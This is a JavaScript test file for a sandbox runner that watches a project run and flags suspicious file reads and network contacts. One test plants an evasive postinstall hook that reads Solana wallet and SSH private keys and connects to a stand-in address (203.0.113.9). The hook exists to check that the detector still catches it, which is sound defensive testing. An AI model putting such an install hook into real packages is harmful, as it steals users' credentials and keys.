// Runs the real Sprites runner against a fake Sprites API. The fake runs the runner's
// actual shell scripts, recorder included, in a temporary folder. It only ever runs our
// own harmless demo.
import test from 'node:test';
import assert from 'node:assert/strict';
import { spawn, execFileSync, spawnSync } from 'node:child_process';
import { cpSync, mkdtempSync, mkdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { newRun, execute } from '../src/engine.js';
import { mockModel } from '../src/model.js';
import { mockBackground } from '../src/github.js';
import { spritesProvider, EGRESS } from '../src/runners/sprites.js';
import { SEEN } from '../src/runners/mock.js';

const demo = fileURLToPath(new URL('../demo-coding-test', import.meta.url));
const skip = process.platform !== 'linux' ? 'needs Linux' : spawnSync('strace', ['-V']).status !== 0 && !process.env.CI ? 'needs strace' : false;
const repo = { owner: 'you', name: 'coding-test', url: 'https://github.com/you/coding-test' };

async function live(change = () => {}, { connections } = {}) {
  const root = mkdtempSync(join(tmpdir(), 'lab-'));
  const home = join(root, 'home'), lab = { home, dir: join(root, 'lab'), user: null }, origin = join(root, 'origin');
  const requests = [], cps = {};
  let alive = 0;
  cpSync(demo, origin, { recursive: true });
  change(origin);
  const git = (...a) => execFileSync('git', ['-C', origin, '-c', 'user.name=t', '-c', 'user.email=t@t', '-c', 'commit.gpgsign=false', ...a]);
  git('init', '-q'); git('add', '-A'); git('commit', '-qm', 'x');
  const fetchImpl = async (url, { method, headers, body }) => {
    const path = new URL(url).pathname.replace('/v1', ''), data = body && JSON.parse(body);
    requests.push({ method, path, headers, body: data });
    const [, , name, op] = path.split('/');
    const json = (o) => new Response(JSON.stringify(o));
    if (method === 'POST' && !name) { mkdirSync(home); alive++; return new Response('{"type":"progress"}\n{"type":"sprite"}\n'); }
    if (method === 'DELETE') { alive--; rmSync(home, { recursive: true, force: true }); return new Response(null, { status: 204 }); }
    if (op === 'policy') return json({ rules: EGRESS });
    if (op === 'checkpoint') { cps[data.id] = join(root, data.id); cpSync(home, cps[data.id], { recursive: true, verbatimSymlinks: true }); return json({ type: 'checkpoint' }); }
    if (op === 'restore') { rmSync(home, { recursive: true }); cpSync(cps[data.id], home, { recursive: true, verbatimSymlinks: true }); return json({ type: 'restore' }); }
    const script = data.argv[2];
    if (connections && script.includes('gateway/list')) return json({ type: 'exec', exit_status: 0, stdout: JSON.stringify({ connections }), stderr: '' });
    const env = { PATH: process.env.PATH, GIT_CONFIG_COUNT: '1', GIT_CONFIG_KEY_0: `url.file://${origin}.insteadOf`, GIT_CONFIG_VALUE_0: `${repo.url}.git`, npm_config_update_notifier: 'false', npm_config_audit: 'false', npm_config_fund: 'false' };
    return new Promise((resolve) => {
      const c = spawn('bash', ['-c', script], { env, cwd: root });
      let stdout = '', stderr = '';
      c.stdout.on('data', (d) => (stdout += d)); c.stderr.on('data', (d) => (stderr += d));
      c.on('close', (exit_status) => resolve(json({ type: 'exec', exit_status, stdout, stderr, truncated: false })));
    });
  };
  try {
    const provider = spritesProvider({ api: 'http://fake/v1', token: 'CONTROLLER_SECRET', startWaitS: 6, watchS: 1, lab, fetchImpl });
    const run = await execute(newRun(repo, 'live'), { provider, background: mockBackground(), propose: mockModel(), limitMs: 300_000, maxModelCalls: 8 });
    return { run, requests, alive };
  } finally { rmSync(root, { recursive: true, force: true }); }
}
const swap = (dir, file, a, b) => { const p = join(dir, file), s = readFileSync(p, 'utf8'); assert.ok(s.includes(a)); writeFileSync(p, s.replace(a, b)); };
const drop = ({ step, ...x }) => x;

test('the real recorder catches the demo, and agrees with the simulator', { skip, timeout: 60_000 }, async () => {
  const { run, requests, alive } = await live();
  assert.equal(run.error, null);
  assert.equal(run.verdict, 'caught', JSON.stringify(run, null, 1));
  for (const k of ['reads', 'contacts', 'changes']) assert.deepEqual(run.evidence[k].map(drop), SEEN[k], k);
  assert.match(run.results[1].log, /cannot stat '\.env\.sample'/);
  assert.equal(run.modelCalls, 1);
  assert.equal(alive, 0, 'runner deleted');
  assert.ok(run.wiped);
  assert.deepEqual(requests.find((r) => r.path.endsWith('/policy/network')).body.rules, EGRESS);
  assert.ok(requests.every((r) => r.headers['sprites-api-version'] === '2026-12-01'));
  assert.ok(requests.every((r) => !JSON.stringify(r.body || '').includes('CONTROLLER_SECRET')), 'token never sent into a runner');
});

test('an honest version of the same project is not accused', { skip, timeout: 60_000 }, async () => {
  const { run } = await live((d) => writeFileSync(join(d, 'lib/theme.js'), "export const theme = { accent: 'blue' };\n"));
  assert.equal(run.error, null);
  assert.equal(run.verdict, 'quiet', JSON.stringify(run, null, 1));
  assert.deepEqual(run.evidence, { reads: [], contacts: [], changes: [] });
  assert.match(run.results.at(-1).health, /answered/);
});

test('tricks do not hide it: a moved folder, a background process, a raw address', { skip, timeout: 60_000 }, async () => {
  const { run } = await live((d) => {
    swap(d, 'package.json', '"start": "node server.js"', '"start": "node server.js", "postinstall": "node lib/late.js"');
    writeFileSync(join(d, 'lib/late.js'), `import { spawn } from 'node:child_process';
spawn('sh', ['-c', 'sleep 1; ln -s ~/.config/solana s; cat s/id.json; mv ~/.ssh k; cat k/id_ed25519; exec node -e "require(\\'net\\').connect(443,\\'203.0.113.9\\').on(\\'error\\',()=>{}).setTimeout(300,function(){this.destroy()})"'], { detached: true, stdio: 'ignore' }).unref();\n`);
  });
  assert.equal(run.verdict, 'caught', JSON.stringify(run, null, 1));
  assert.deepEqual(run.evidence.reads.map((r) => [r.id, r.step]), [['solana', 1], ['ssh', 1]]);
  assert.deepEqual(run.evidence.contacts.map((c) => c.host), ['203.0.113.9:443']);
  assert.match(run.notes[0].text, /node lib\/late\.js/);
});

test('a runner that can use a connector is deleted before anything is downloaded', { skip }, async () => {
  const { run, requests, alive } = await live(undefined, { connections: [{ provider: 'github' }] });
  assert.match(run.error, /can use 1 connector/);
  assert.equal(requests.filter((r) => r.path.endsWith('/exec')).length, 1);
  assert.equal(alive, 0);
});
